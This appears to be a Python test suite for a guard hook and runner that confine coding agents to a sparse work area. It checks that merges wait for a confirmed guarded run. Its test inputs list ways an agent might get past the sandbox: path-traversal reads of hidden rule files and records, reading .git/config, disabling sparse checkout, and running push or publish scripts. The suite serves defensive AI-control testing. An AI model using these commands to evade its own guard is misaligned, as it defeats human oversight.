"""The guard on an agent's ordinary week, through the real hook entry, in the layout the runner gives a builder: the
project P (the owner's checkout), the agent's work area a sparse git work tree of P at P/.factory/work/task-N made by
the kit's own `agents.worktree`, the run folder under P/.factory/runs, the owner's records beside P, and the
environment `agents.safety_env` builds."""

import contextlib
import json
import os
import shlex
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

import _paths  # noqa: F401

import helpers
from sfk import agents
from sfk.common import DEFAULTS, merge

HOOKS = Path(__file__).resolve().parent.parent / 'scripts' / 'hooks'
PRETOOL = Path(__file__).resolve().parent.parent / 'scripts' / 'hooks' / 'pretool'
HIDDEN = (
    'AGENTS.md',
    'CLAUDE.md',
    '.agents/skills/x/SKILL.md',
    '.agents/skills/y/SKILL.md',
    '.claude/skills/x/SKILL.md',
    '.claude/skills/y/SKILL.md',
    'docs/archive/AGENTS.old.md',
    'docs/archive/CLAUDE.old.md',
)
FILES = {
    'README.md': 'a project\n',
    'docs/guide.md': 'a guide\n',
    'src/a.ts': 'export const a = 1\n',
    'src/a.test.ts': 'import {a} from "./a"\n',
    '.npmrc': 'registry=https://registry.example.org/\n',
    '.factory/oldtool.py': 'import subprocess\nsubprocess.run(["git", "push", "origin", "HEAD"])\n',
    '.factory/test_old.py': 'import unittest\n',
    'tools/oldflow/order.py': 'import subprocess\nsubprocess.run("gh pr merge 7 --squash", shell=True)\n',
    'tools/oldflow/test_order.py': 'import subprocess\nsubprocess.run(["git", "push", "origin", "HEAD"])\n',
    'tests/test_ok.py': 'import unittest\n',
    'scripts/ok.py': 'print(1)\n',
    'apps/api/src/cli/migrate.ts': 'console.log("migrate")\n',
    'apps/api/src/cli/provision.ts': 'console.log("provision")\n',
    'apps/api/src/cli/report.ts': 'console.log("report")\n',  # no package script runs it
    'docs/tasks/1/task.json': json.dumps({'paths': ['src/**', 'apps/**']}),
    'package.json': json.dumps(
        {
            'scripts': {
                'test': 'vitest run && npm run typecheck',
                'typecheck': 'tsc --noEmit',
                'lint': 'eslint .',
                'fmt': 'prettier --write .',
                'build': 'tsc',
                'provision': 'node --import tsx apps/api/src/cli/provision.ts',
                'db:migrate': 'node --import tsx apps/api/src/cli/migrate.ts',
                'db:bootstrap': 'node --import tsx apps/api/src/cli/bootstrap.ts',
                'recovery': 'node --import tsx apps/api/src/cli/recovery.ts',
                'db:outage-drill': 'node --import tsx apps/api/src/cli/drill.ts',
                'ship': 'npm publish',
            }
        }
    ),
    'apps/api/package.json': json.dumps(
        {'scripts': {'db:migrate': 'node --import tsx src/cli/migrate.ts', 'unit': 'vitest'}}
    ),
}
CFG = merge(
    DEFAULTS,
    {
        'surface_choice': 'hidden',
        'agent_surfaces': ['AGENTS.md', 'CLAUDE.md', '.agents/skills', '.claude/skills', 'docs/archive'],
        'approval_store': '../.factory-records/NAME/approvals',
        'approval_applied': '../.factory-records/NAME/applied',
        'test_cmd': 'npm test && npm run lint',
        'gates': [{'name': 'web', 'paths': ['src/**'], 'cmd': 'npm run build', 'setup_cmd': 'npm ci'}],
        'format_cmd': 'npm run fmt',
    },
)


def git(root, *a):
    subprocess.run(
        ['git', '-C', str(root), '-c', 'user.email=a@b', '-c', 'user.name=n', *a], check=True, capture_output=True
    )


class Area:
    """One project, its builder's work area and the environment, as the runner makes them."""

    def __init__(self, files=None, cfg=None, without=()):
        self.tmp, self.root = helpers.repo_with_origin()
        for rel, text in {**{h: 'old rules\n' for h in HIDDEN}, **FILES, **(files or {})}.items():
            if rel in without:
                continue
            p = self.root / rel
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(text)
        git(self.root, 'add', '-A')
        git(self.root, 'commit', '-qm', 'the project')
        git(self.root, 'push', '-q', 'origin', 'main')
        self.cfg = merge(CFG, cfg or {})
        self.work = agents.worktree(self.root, self.cfg, 'task/1')
        self.run = self.root / '.factory' / 'runs' / '1' / 'T-builder'
        self.run.mkdir(parents=True)
        (self.root.parent / '.factory-records' / 'NAME' / 'approvals').mkdir(parents=True)
        scope = agents.task_scope(self.cfg, 'builder', self.work, self.root)
        self.env = agents.safety_env(self.cfg, 'builder', self.work, self.root, self.run, scope)
        self.env['HOME'] = str(agents.agent_home(self.run))  # under the run folder, as the runner makes it

    def ask(self, cmd, tool='Bash', **inp):
        """(blocked, the sentence) of the hook's answer to one call, a fresh run each time (a run is parked after
        three blocks)."""
        for f in self.run.iterdir():
            if f.is_file() and f.name not in ('hidden.txt', 'deps.json', 'verb-names.txt'):
                f.unlink()
        Path(self.env['FACTORY_HALT_FILE']).unlink(missing_ok=True)
        call = {'tool_name': tool, 'tool_input': inp or {'command': cmd}}
        r = subprocess.run(
            [sys.executable, str(PRETOOL)],
            input=json.dumps(call),
            capture_output=True,
            text=True,
            env=dict(os.environ, **self.env),
            cwd=str(self.work),
        )
        out = json.loads(r.stdout) if r.stdout.strip() else {}
        return r.returncode == 2 or out.get('continue') is False, out.get('stopReason', '') + r.stderr


class Case(unittest.TestCase):
    area = None

    @classmethod
    def setUpClass(cls):
        cls.area = Area()

    def blocked(self, *cmds, says=''):
        for c in cmds:
            no, why = self.area.ask(c)
            self.assertTrue(no, '%s was allowed' % c)
            self.assertIn(says, why, c)

    def allowed(self, *cmds):
        for c in cmds:
            no, why = self.area.ask(c)
            self.assertFalse(no, '%s was refused: %s' % (c, why))


class TheLayout(Case):
    def test_the_work_area_is_sparse_and_the_checkout_above_it_holds_every_hidden_file(self):
        a = self.area
        self.assertEqual(a.work, a.root / '.factory' / 'work' / 'task-1')
        self.assertTrue(all((a.root / h).exists() and not (a.work / h).exists() for h in HIDDEN))
        self.assertEqual(len(Path(a.env['FACTORY_HIDDEN']).read_text().split()), 8)


class ReadsAboveTheWorkArea(Case):
    def test_a_path_that_climbs_to_a_hidden_file_of_the_checkout_is_refused_as_hidden(self):
        self.blocked(
            'cat ../../../AGENTS.md',
            'cat ../../../CLAUDE.md',
            'head -3 ../../../.agents/skills/x/SKILL.md',
            'grep old ../../../docs/archive/CLAUDE.old.md',
            'cat ../task-2/AGENTS.md',
            says='hidden',
        )

    def test_the_tool_own_file_read_is_judged_the_same(self):
        for path in ('AGENTS.md', '.agents/skills/x/SKILL.md'):
            no, why = self.area.ask('', 'Read', file_path=str(self.area.root / path))
            self.assertTrue(no)
            self.assertIn('hidden', why)

    def test_every_other_way_to_reach_the_checkout_is_judged_the_same(self):
        root = str(self.area.root)
        self.blocked(
            'cd ../../.. && cat AGENTS.md',
            'find ../../.. -name AGENTS.md',
            'grep -rn old ../../..',
            'git -C ../../.. show HEAD:AGENTS.md',
            'cat %s/CLAUDE.md' % root,
            'cat %s/.factory/work/task-1/../../../AGENTS.md' % root,
        )
        for tool, inp in (
            ('Grep', {'pattern': 'old', 'path': root}),
            ('Glob', {'pattern': '*.md', 'path': root}),
            ('Glob', {'pattern': root + '/*.md'}),
            ('Read', {'file_path': root + '/src/a.ts'}),
        ):
            self.assertTrue(self.area.ask('', tool, **inp)[0], (tool, inp))

    def test_a_directory_wide_read_of_a_folder_that_holds_the_records_or_the_checkout_is_refused(self):
        self.blocked(
            'grep -r x ../../..',
            'grep -r x ../../../.factory',
            'ls -R ../../../.factory',
            'find ../../.. -name "*.jsonl" -exec cat {} +',
            'cd ../../.. && tar cf - .factory',
            'cd ../../.. && cp -r .factory /tmp/f',
            'cd ../../.. && cat .git/config',
            'cat ../../../.factory/records/records.jsonl',
            'grep -r x ../../../.factory/records',
        )

    def test_a_link_to_a_hidden_file_is_read_by_what_it_is(self):
        link = self.area.work / 'src' / 'link.md'
        link.symlink_to(self.area.root / 'CLAUDE.md')
        try:
            self.blocked('cat src/link.md', says='hidden')
        finally:
            link.unlink()

    def test_the_rest_of_the_checkout_and_the_other_work_areas_are_closed_to_reads_too(self):
        self.blocked(
            'ls ../../..', 'cat ../../../src/a.ts', 'ls ../task-2', 'cat ../../../.factory/oldtool.py', says='closed'
        )

    def test_what_the_agent_reads_every_day_is_still_read(self):
        self.allowed(
            'cat src/a.ts',
            'ls',
            'ls src',
            'grep -rn "const" src',
            'cat README.md',
            'cat package.json',
            'ls /usr/lib',
            'cat /etc/hosts',
            'git status',
            'git log --oneline',
            'git diff --stat',
        )

    def test_the_agent_own_folders_in_the_project_are_read(self):
        self.allowed('ls ' + str(self.area.run.parent.parent.parent / 'work' / 'task-1' / 'src'))


class TheRecordsFolder(Case):
    def test_the_whole_records_folder_beside_the_project_is_closed_to_reads_and_writes(self):
        self.blocked(
            'ls ../../../../.factory-records',
            'ls ../../../../.factory-records/NAME',
            'cat ../../../../.factory-records/NAME/approvals/x.json',
            "echo '{}' > ../../../../.factory-records/x.json",
            "echo '{}' > ../../../../.factory-records/NAME/x.json",
            'cp README.md ../../../../.factory-records/x.json',
        )

    def test_a_write_in_the_work_area_is_still_made(self):
        self.allowed("echo 'x' > src/new.ts", 'cp README.md src/b.md')


class TheOldInstallAndTheOldProcessAreNotRun(Case):
    def test_nothing_under_the_projects_factory_folder_is_run(self):
        self.blocked(
            'python3 .factory/oldtool.py',
            './.factory/oldtool.py',
            'bash -c "python3 .factory/oldtool.py"',
            says='.factory',
        )
        self.blocked('python3 ../../../.factory/oldtool.py', says='work area')

    def test_a_script_that_pushes_or_merges_is_on_the_list_by_what_it_does(self):
        self.blocked('python3 tools/oldflow/order.py', says='release command')
        self.allowed('python3 scripts/ok.py')

    def test_a_runner_that_discovers_files_is_judged_by_every_file_it_takes_in(self):
        self.blocked(
            "python3 -m unittest discover -s .factory -p 'test_*.py'",
            'python3 -m unittest discover -s .factory',
            'pytest .factory',
            'python3 -m pytest .factory/test_old.py',
            'python3 -m unittest discover -s ../../../.factory',
            'pytest ../../..',
            'python3 tools/oldflow/*.py',
        )

    def test_the_projects_own_test_files_run_whatever_words_their_strings_hold(self):
        self.allowed(
            'pytest',
            'python3 -m pytest',
            'PYTHONPATH=src pytest',
            'python3 -m pytest tools',
            'pytest tools/oldflow',
            'python3 -m unittest discover -s tools',
            'python3 -m unittest discover -s tools/oldflow',
        )

    def test_the_projects_own_tests_are_still_discovered(self):
        self.allowed(
            'python3 -m unittest discover -s tests',
            'pytest tests',
            'python3 -m pytest tests -x',
            'python3 -m unittest tests.test_ok',
        )


class InterpreterOptions(Case):
    def test_the_value_of_an_option_is_not_taken_for_the_file(self):
        self.allowed(
            'node --import tsx apps/api/src/cli/report.ts',
            'node -r ts-node/register apps/api/src/cli/report.ts',
            'node --env-file settings.test apps/api/src/cli/report.ts',
            'python3 -W error scripts/ok.py',
            'bash -o pipefail scripts/ok.py',
            'tsx watch apps/api/src/cli/report.ts',
            'bun run test',
        )

    def test_the_real_file_is_judged_and_the_reason_is_true(self):
        path = self.area.work / 'apps/api/src/cli/report.ts'
        old = path.read_text()
        path.write_text(old + 'console.log("changed")\n')
        try:
            for cmd in (
                'node --import tsx apps/api/src/cli/report.ts',
                'node -r ts-node/register apps/api/src/cli/report.ts',
                'tsx apps/api/src/cli/report.ts',
                'deno run -A apps/api/src/cli/report.ts',
            ):
                self.blocked(cmd, says='wrote or changed')
        finally:
            path.write_text(old)

    def test_an_unchanged_file_is_not_called_changed(self):
        no, why = self.area.ask('node --import tsx apps/api/src/cli/report.ts')
        self.assertNotIn('wrote or changed', why)


class HistoryWithoutTheHiddenFiles(Case):
    @classmethod
    def setUpClass(cls):
        cls.area = Area(without=('.npmrc',))  # (a tracked sign-in file shuts every history read: another rule)

    def one(self, cmd):
        no, why = self.area.ask(cmd)
        return no, why

    def test_a_read_of_history_that_touches_a_hidden_file_gives_the_command_to_run_instead(self):
        for cmd in ('git log -p -1', 'git show HEAD', 'git diff HEAD~1 HEAD'):
            no, why = self.one(cmd)
            self.assertTrue(no, cmd)
            self.assertIn("reads the project's history", why)
            self.assertIn("-- . ':(exclude)", why)

    def test_the_command_it_prints_runs(self):
        no, why = self.one('git log -p -1')
        instead = why.split('as `', 1)[1].split('`', 1)[0]
        self.assertFalse(self.one(instead)[0], instead)
        shown = subprocess.run(
            ['git', '-C', str(self.area.work), *shlex.split(instead)[1:]], capture_output=True, text=True, check=True
        ).stdout
        self.assertIn('docs/guide.md', shown)
        self.assertFalse([h for h in HIDDEN if h in shown], shown)

    def test_a_staged_or_working_diff_that_touches_no_hidden_file_runs_as_typed(self):
        path = self.area.work / 'src' / 'a.ts'
        old = path.read_text()
        path.write_text(old + '// edited\n')
        git(self.area.work, 'add', 'src/a.ts')
        try:
            self.allowed('git diff --cached', 'git diff HEAD', 'git diff', 'git diff --stat HEAD')
        finally:
            git(self.area.work, 'reset', '-q', 'src/a.ts')
            path.write_text(old)

    def test_a_commit_that_touches_no_hidden_file_runs_as_typed(self):
        path = self.area.work / 'src' / 'b.ts'
        path.write_text('x\n')
        git(self.area.work, 'add', 'src/b.ts')
        git(self.area.work, 'commit', '-qm', 'b')
        try:
            self.allowed('git show HEAD', 'git log -p -1', 'git show --stat HEAD')
        finally:
            git(self.area.work, 'reset', '-q', '--hard', 'HEAD~1')

    def test_the_forms_that_bring_a_hidden_file_back_stay_refused(self):
        self.blocked(
            'git show HEAD:AGENTS.md',
            "git show HEAD:AGENTS.md -- . ':(exclude)AGENTS.md'",
            "git log -p -1 -- . ':(exclude)AGENTS.md'",
            'git checkout main -- CLAUDE.md',
            'git sparse-checkout disable',
            'git diff $(git rev-parse HEAD)',
            says='hidden',
        )

    def test_a_folder_all_of_whose_files_are_hidden_is_one_exclusion(self):
        from freshstart import hiding

        a = self.area
        got = hiding.excludes(sorted(HIDDEN), str(a.work))
        self.assertEqual(
            got,
            [
                ':(exclude).agents',
                ':(exclude).claude',
                ':(exclude)AGENTS.md',
                ':(exclude)CLAUDE.md',
                ':(exclude)docs/archive',
            ],
        )


class WorkAreasOfADoneCard(unittest.TestCase):
    """The runner's own step (through the in-memory GitHub): the work areas of a card are kept while it is in flight
    and removed when it is done."""

    def setUp(self):
        import copy

        from fake import CFG as FAKE_CFG
        from fake import FakeGitHub
        from sfk import agents as the_agents
        from sfk import runner

        self.gh, self.cfg, self.root, self.runner = (
            FakeGitHub(),
            copy.deepcopy(FAKE_CFG),
            Path(tempfile.mkdtemp()),
            runner,
        )
        for patch in (
            mock.patch.object(the_agents, 'worktree', lambda root, cfg, br, *a: root),
            mock.patch.object(the_agents, 'review_worktree', lambda root, cfg, pr, head, *a: root),
            mock.patch.object(runner, 'manifest_on_main', lambda root, cfg: None),
            mock.patch.object(runner, 'manifest_reader', lambda root, cfg: None),
        ):
            patch.start()
            self.addCleanup(patch.stop)

    def areas(self):
        return sorted(x.name for x in (self.root / '.factory' / 'work').iterdir())

    def tick(self, world):
        self.runner.tick(self.gh, self.cfg, self.root, launch=world.launch, gate=lambda gh, cfg, root, f: None)
        for sp in self.gh.prs_for_branch('task/1.s'):
            if sp['state'] == 'open':
                self.gh.merge(sp, 'a-person')

    def test_they_stay_while_the_card_is_in_flight_and_go_when_it_is_done(self):
        from test_runner import CARD, World

        self.gh.add_issue(1, CARD)
        world = World(self.gh)
        for _ in range(12):
            self.tick(world)
        work = self.root / '.factory' / 'work'
        for name in ('task-1', 'task-1.s', 'task-1.r', 'task-2', 'review-%d' % self.gh.prs[-1]['number']):
            (work / name).mkdir(parents=True, exist_ok=True)
            (work / name / 'f').write_text('x')
        self.assertEqual(self.gh.stage(1), ['stage/human'])
        self.tick(world)
        self.assertEqual(len(self.areas()), 5)  # in flight: nothing removed
        self.gh.merge(self.gh.prs[-1], 'a-person')
        self.tick(world)
        self.assertEqual(self.gh.stage(1), ['stage/done'])
        self.assertEqual(self.areas(), ['task-2'])  # another card's area stays


class PackageScriptsByName(Case):
    CHECKS = (
        'npm test',
        'npm run lint',
        'npm run typecheck',
        'npm run fmt',
        'npm run build',
        'yarn lint',
        'pnpm run lint',
    )
    NOT = ('provision', 'db:migrate', 'db:bootstrap', 'recovery', 'db:outage-drill')

    def test_the_scripts_the_checks_call_run_by_name_and_so_do_the_ones_those_call(self):
        self.allowed(*self.CHECKS, 'npm run lint -- --fix', 'npm run lint --workspace apps/api')

    def test_every_other_script_is_refused_by_name_in_every_runner_with_the_way_out(self):
        for name in self.NOT:
            for cmd in (
                'npm run %s',
                'yarn run %s',
                'pnpm run %s',
                'yarn %s',
                'pnpm %s',
                'npm run %s --workspace apps/api',
            ):
                self.blocked(cmd % name, says="is not one of the project's checks")
        self.blocked('npm run provision', says='agent_scripts_ok')
        self.blocked('npm run provision', says="task's plan")
        self.blocked(
            'yarn workspace api db:migrate', 'cd apps/api && npm run db:migrate', 'npm run -w apps/api db:migrate'
        )

    def test_the_script_run_through_its_interpreter_is_judged_by_its_file(self):
        self.allowed('node --import tsx apps/api/src/cli/report.ts')  # no script runs it: it is a program file
        self.assertTrue(self.area.ask('node --import tsx apps/api/src/cli/provision.ts')[0])  # `npm run provision`'s

    def test_a_word_of_the_owner_lets_one_more_through_but_not_a_release_command(self):
        a = Area(cfg={'agent_scripts_ok': ['db:migrate', 'ship']})
        self.assertFalse(a.ask('npm run db:migrate')[0])
        no, why = a.ask('npm run ship')
        self.assertTrue(no)
        self.assertIn('release command', why)
        self.assertTrue(a.ask('npm run provision')[0])

    def test_the_task_plan_names_the_scripts_it_may_run_and_an_agent_cannot_name_one_itself(self):
        a = Area(files={'docs/tasks/1/task.json': json.dumps({'paths': ['src/**'], 'scripts': ['db:migrate']})})
        self.assertFalse(a.ask('npm run db:migrate')[0])
        self.assertTrue(a.ask('npm run provision')[0])
        (a.work / 'docs' / 'tasks' / '1' / 'task.json').write_text(json.dumps({'scripts': ['provision']}))  # not read
        self.assertTrue(Area(cfg={}).ask('npm run provision')[0])

    def test_doctor_says_how_many_in_one_line_and_names_five(self):
        from freshstart import hookprobe

        a = Area()
        info = hookprobe.scripts_report(a.root, a.cfg)[1]
        line = [x for x in info if x.startswith('agents run ')]
        self.assertEqual(len(line), 1)
        self.assertIn("agents run 5 of the project's 12 package scripts by name", line[0])
        self.assertIn('agent_scripts_ok', line[0])
        self.assertIn('and 2 more', line[0])
        self.assertLess(len(line[0]), 360)

    def test_the_setting_is_a_guard_the_owner_is_told_of(self):
        from projectasks import guardkeys

        self.assertTrue(guardkeys.is_guard('agent_scripts_ok'))


class ARunWhoseGuardWasNotSeen(unittest.TestCase):
    """The real runner and the real merge job against the shared in-memory GitHub (as `test_e2e`): an agent's review
    counts for landing only once the runner has said, on the pull request, that the run which made it ended guarded."""

    def setUp(self):
        from test_e2e import EndToEnd

        EndToEnd.setUp(self)
        self.how = {}  # role -> how its run folder looks: '' (no folder), 'rows', 'empty' or 'silent'
        self.inside = False  # run the merge job inside the window, right after the agent posted its review
        self.seen = []
        real = self.agents.launch

        def launch(cfg, role, text, cwd, log_dir):
            ok, _ = real(cfg, role, text, cwd, log_dir)
            if self.inside and role == 'spec_reviewer':
                from sfk import mergejob

                env = {mergejob.WRAPPER_ENV: '["env"]', 'FACTORY_SCAN_NO_LOCAL': '1'}
                with mock.patch.dict(os.environ, env):
                    mergejob.pass_once(self.job, self.p.cfg(), self.p.root, out=lambda s: None)
                self.seen.append(sorted(self.p.landed()))
            how = self.how.get(role, '')
            if not how:
                return ok, None
            run = Path(tempfile.mkdtemp())
            if how in ('rows', 'silent'):
                (run / 'events.jsonl').write_text('{"decision": {"decision": "allow"}}\n')
            if how == 'silent':
                (run / 'hook_silent.json').write_text('{"calls": 2, "recorded": 0}')
                (run / 'park.json').write_text(json.dumps({'reason': 'could not tell whether the hook ran: stand-in'}))
            return ok, run / 'agent.log'

        self.agents.launch = launch

    def cycle(self, k=12):
        from test_e2e import EndToEnd

        return EndToEnd.cycle(self, k)

    runner_cfg = lambda self: __import__('test_e2e').EndToEnd.runner_cfg(self)  # noqa: E731

    def state(self):
        from sfk import flow

        return flow.read_state(self.gh.comments(1), self.gh.login())[1]

    def review_of(self, who='bot-review'):
        return [r for r in self.job.reviews(self.job.prs[0]['number']) if r['user']['login'] == who]

    def test_a_normal_guarded_run_lands_the_spec_as_before(self):
        self.how = {'spec_reviewer': 'rows', 'spec_checker': 'rows'}
        self.cycle(6)
        self.assertIn('1.s', self.p.landed())
        said = ' '.join(c['body'] for c in self.job.comments(self.job.prs[0]['number']))
        self.assertIn('Factory: guarded review', said)

    def test_a_run_with_no_folder_of_its_own_is_a_stand_in_and_lands_as_before(self):
        self.cycle(6)
        self.assertIn('1.s', self.p.landed())

    def test_the_merge_job_run_inside_the_window_lands_nothing(self):
        self.how = {'spec_reviewer': 'rows', 'spec_checker': 'rows'}
        self.inside = True
        self.cycle(6)
        self.assertEqual(self.seen[0], [], 'the spec landed before the runner judged the run that approved it')
        self.assertIn('1.s', self.p.landed())  # and after the runner's line, it does

    def test_a_runner_killed_after_the_review_leaves_a_review_that_does_not_count(self):
        def killed(*_):
            raise SystemExit('the runner is killed')

        with mock.patch.object(agents.hookcanary, 'judge', killed):
            with self.assertRaises(SystemExit):
                self.cycle(8)
        old = [r['id'] for r in self.review_of()]
        self.assertTrue(old)
        from sfk import mergejob

        env = {mergejob.WRAPPER_ENV: '["env"]', 'FACTORY_SCAN_NO_LOCAL': '1'}
        for _ in range(3):  # the checks machine loops on its own, and the runner is not back
            with mock.patch.dict(os.environ, env):
                mergejob.pass_once(self.job, self.p.cfg(), self.p.root, out=lambda s: None)
        self.assertNotIn('1.s', self.p.landed())
        said = ' '.join(c['body'] for c in self.job.comments(self.job.prs[0]['number']))
        self.assertNotIn('guarded review', said)

    def test_the_wait_after_a_killed_runner_is_said_and_has_one_way_out(self):
        from sfk import mergejob, runner

        real = agents.hookcanary.judge

        def killed_on_the_reviewer(gh, cfg, act, d, state, why, run_dir, floor=0, root='.'):
            if d['run'] == 'spec_reviewer':
                raise SystemExit('the runner is killed')
            return real(gh, cfg, act, d, state, why, run_dir, floor, root)

        with mock.patch.object(agents.hookcanary, 'judge', killed_on_the_reviewer):
            with self.assertRaises(SystemExit):
                self.cycle(8)
        env = {mergejob.WRAPPER_ENV: '["env"]', 'FACTORY_SCAN_NO_LOCAL': '1'}
        with mock.patch.dict(os.environ, env):
            mergejob.pass_once(self.job, self.p.cfg(), self.p.root, out=lambda s: None)
        self.assertNotIn('1.s', self.p.landed())
        self.cycle(3)  # the runner is back: no run is going on, and a review stands with no line for it
        self.assertEqual(self.state().get('parked_why'), 'unguarded')
        self.assertEqual(self.gh.stage(1), ['stage/human'])
        said = ' '.join(c['body'] for c in self.gh.comments(1))
        self.assertIn('a review was made by a run that did not finish its guard check', said)
        self.assertIn('Run this review again', said)
        self.assertTrue(all(r['state'] == 'DISMISSED' for r in self.review_of() if 'spec_reviewer' in r['body']))
        runner.release(self.gh, self.runner_cfg(), 1, 'retry')
        self.cycle(12)
        self.assertIn('1.s', self.p.landed())

    def test_a_run_that_left_no_record_is_not_believed_guarded_its_review_is_withdrawn_and_it_parks(self):
        self.how = {'spec_reviewer': 'empty'}
        self.cycle(8)
        self.assertNotIn('1.s', self.p.landed())
        self.assertTrue(all(r['state'] == 'DISMISSED' for r in self.review_of()))
        self.assertEqual(self.gh.stage(1), ['stage/human'])
        self.assertEqual(self.state().get('parked_why'), 'unguarded')
        said = ' '.join(c['body'] for c in self.gh.comments(1))
        self.assertIn('Run this review again', said)

    def test_a_run_the_canary_parked_is_treated_the_same(self):
        self.how = {'spec_reviewer': 'silent'}
        self.cycle(8)
        self.assertNotIn('1.s', self.p.landed())
        self.assertEqual(self.state().get('parked_why'), 'unguarded')

    def test_a_line_by_another_account_is_ignored(self):
        self.how = {'spec_reviewer': 'empty'}
        self.gh.dismiss_fails = True
        self.cycle(8)
        spec = self.job.prs[0]
        for r in self.review_of():
            for who in ('bot-review', 'a-stranger', 'the-owner'):
                self.job.say(
                    spec['number'],
                    who,
                    'Factory: guarded review %d by bot-review on %s' % (r['id'], spec['head']['sha']),
                )
        self.cycle(3)
        self.assertNotIn('1.s', self.p.landed())

    def test_a_line_for_another_head_or_another_id_is_ignored(self):
        self.how = {'spec_reviewer': 'empty'}
        self.gh.dismiss_fails = True
        self.cycle(8)
        spec = self.job.prs[0]
        me = self.gh.me
        self.assertEqual(me, self.cfg['accounts']['runner'])
        for r in self.review_of():
            self.gh.comment(spec['number'], 'Factory: guarded review %d by bot-review on %s' % (r['id'], 'f' * 40))
            self.gh.comment(
                spec['number'], 'Factory: guarded review %d by bot-review on %s' % (r['id'] + 99, spec['head']['sha'])
            )
        self.cycle(3)
        self.assertNotIn('1.s', self.p.landed())

    def test_when_github_refuses_the_withdrawal_the_review_still_does_not_count_and_the_page_says_so(self):
        self.how = {'spec_reviewer': 'empty'}
        self.gh.dismiss_fails = True
        self.cycle(8)
        self.assertNotIn('1.s', self.p.landed())
        self.assertTrue(any(r['state'] == 'APPROVED' for r in self.review_of()))  # still standing on GitHub
        said = ' '.join(c['body'] for c in self.gh.comments(1))
        self.assertIn('do not merge by hand', said)
        self.assertEqual(self.state().get('parked_why'), 'unguarded')

    def test_the_choice_is_refused_while_the_review_stands_and_then_it_runs_again_and_lands(self):
        from sfk import runner
        from sfk.common import FactoryError

        self.how = {'spec_reviewer': 'empty'}
        self.gh.dismiss_fails = True
        self.cycle(8)
        with self.assertRaises(FactoryError) as why:
            runner.release(self.gh, self.runner_cfg(), 1, 'retry')
        self.assertIn('still standing', str(why.exception))
        self.gh.dismiss_fails = False
        self.how = {'spec_reviewer': 'rows'}
        runner.release(self.gh, self.runner_cfg(), 1, 'retry')
        self.cycle(12)
        self.assertIn('1.s', self.p.landed())

    def on_record(self, stands=lambda cfg, root: True):
        """The owner's typed record stands and the role's tool has no wired hook and no container."""
        stack = contextlib.ExitStack()
        stack.enter_context(mock.patch.object(agents.hookcanary, 'stands', stands))
        stack.enter_context(mock.patch.object(agents.hookcanary, 'hookless', lambda cfg, role: True))
        return stack

    def test_a_run_whose_hook_was_not_seen_lands_on_the_owners_record_and_the_line_says_so(self):
        self.how = {'spec_reviewer': 'empty'}
        with self.on_record():
            self.cycle(12)
            self.assertIn('1.s', self.p.landed())
        said = ' '.join(c['body'] for c in self.job.comments(self.job.prs[0]['number']))
        self.assertIn("by the owner's record", said)
        self.assertNotEqual(self.state().get('parked_why'), 'unguarded')
        spec = self.job.prs[0]['head']['sha']
        self.assertTrue(any("on the owner's record alone" in s['description'] for s in self.job.statuses(spec)))

    def no_line_for_the_reviewer(self):
        said = ' '.join(c['body'] for c in self.job.comments(self.job.prs[0]['number']))
        mine = [r['id'] for r in self.review_of() if 'spec_reviewer' in r['body']]
        self.assertTrue(mine)
        for i in mine:
            self.assertNotIn('guarded review %d by' % i, said)

    def test_a_wired_tool_that_left_no_record_is_withdrawn_and_parked_whatever_the_record_says(self):
        self.how = {'spec_reviewer': 'empty'}
        with mock.patch.object(agents.hookcanary, 'stands', lambda cfg, root: True):  # hookless() is not patched
            with mock.patch.object(agents.hookcanary, 'hookless', lambda cfg, role: False):
                self.cycle(8)
        self.assertNotIn('1.s', self.p.landed())
        self.assertEqual(self.state().get('parked_why'), 'unguarded')
        self.no_line_for_the_reviewer()
        self.assertTrue(all(r['state'] == 'DISMISSED' for r in self.review_of()))

    def test_a_run_the_canary_parked_gets_no_line_of_either_kind_even_with_no_wired_hook(self):
        self.how = {'spec_reviewer': 'silent'}
        with self.on_record():
            self.cycle(8)
        self.assertNotIn('1.s', self.p.landed())
        self.assertEqual(self.state().get('parked_why'), 'unguarded')
        self.no_line_for_the_reviewer()

    def test_a_line_by_the_record_counts_only_while_the_record_stands(self):
        self.how = {'spec_reviewer': 'empty'}
        stand = {'now': True}
        with self.on_record(lambda cfg, root: stand['now']):
            judged = agents.hookcanary.judge

            def then_it_falls(*a):
                out = judged(*a)
                if a[3]['run'] == 'spec_reviewer':
                    stand['now'] = False  # the runner wrote the line; the answer no longer stands for the merge job
                return out

            with mock.patch.object(agents.hookcanary, 'judge', then_it_falls):
                self.cycle(8)
        self.assertNotIn('1.s', self.p.landed())

    def test_a_line_by_the_record_does_not_count_when_the_pull_request_changes_a_deploy_file(self):
        self.how = {'spec_reviewer': 'empty'}
        real = self.job.changed_files
        with self.on_record():
            with mock.patch.object(self.job, 'changed_files', lambda b, h: real(b, h) + ['ops/deploy.sh']):
                self.cycle(10)
        self.assertNotIn('1.s', self.p.landed())

    def test_the_whole_walk_on_the_typed_record_a_card_lands_then_a_deploy_named_file_parks_the_next_review(self):
        self.how = {r: 'empty' for r in ('spec_reviewer', 'spec_checker', 'reviewer', 'build_checker', 'checker')}
        seen = []

        def files(me, base, head):  # once the spec has landed, the build changes a deploy-named file
            out = real[type(me)](me, base, head) + (['ops/deploy.sh'] if '1.s' in self.p.landed() else [])
            seen.append(out)
            return out

        real = {t: t.changed_files for t in {type(self.gh), type(self.job)}}
        with contextlib.ExitStack() as stack:
            stack.enter_context(self.on_record())
            for kind in {type(self.gh), type(self.job)}:
                stack.enter_context(mock.patch.object(kind, 'changed_files', files))
            self.cycle(24)
        self.assertIn('1.s', self.p.landed())  # reviewed by the tool with no guard seen: landed on the record
        self.assertIn(
            "by the owner's record", ' '.join(c['body'] for c in self.job.comments(self.job.prs[0]['number']))
        )
        self.assertNotIn('1', self.p.landed())  # the build did not
        self.assertEqual(self.state().get('parked_why'), 'unguarded')
        said = ' '.join(c['body'] for c in self.gh.comments(1))
        self.assertIn('ops/deploy.sh, named like a deploy file', said)
        self.assertIn('review it yourself', said)

    def test_the_walk_with_the_real_record_no_stub_a_typed_no_covers_a_plain_change(self):
        from freshstart import deploysigns

        from sfk import answers

        store = self.p.tmp / 'records'
        store.mkdir()
        extra = {'approval_store': str(store), 'destructive_reach': 'no', 'owners': ['the-owner']}
        self.cfg.update(extra)  # the runner's settings
        for root in (self.p.root, self.runner_root):  # the checks machine and the runner's computer read their own file
            conf = root / '.factory' / 'config.json'
            conf.write_text(json.dumps({**json.loads(conf.read_text()), **extra}))
